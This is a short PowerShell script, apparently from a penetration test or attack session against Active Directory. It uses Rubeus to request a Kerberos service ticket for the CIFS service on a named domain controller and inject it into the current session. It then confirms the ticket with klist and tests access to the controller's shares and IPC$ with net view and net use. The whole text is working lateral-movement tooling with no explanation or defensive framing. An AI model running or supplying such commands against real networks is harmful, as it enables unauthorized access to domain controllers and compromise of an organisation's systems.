$ErrorActionPreference='Continue'
"=== ASKTGS"
$t = & C:\Temp\Rubeus.exe asktgs /service:cifs/dc01.corp.mizanchain.com /dc:10.10.1.10 /enctype:aes256 /ptt 2>&1 | Out-String
$t.Substring([Math]::Max(0,$t.Length-600))
"=== KLIST"; klist 2>&1 | Select-String -Pattern 'Client:|Server:|cifs' | % { $_.Line }
"=== NETVIEW"; net view \\dc01 2>&1 | Out-String
"=== IPC"; net use \\dc01\IPC$ 2>&1 | Out-String
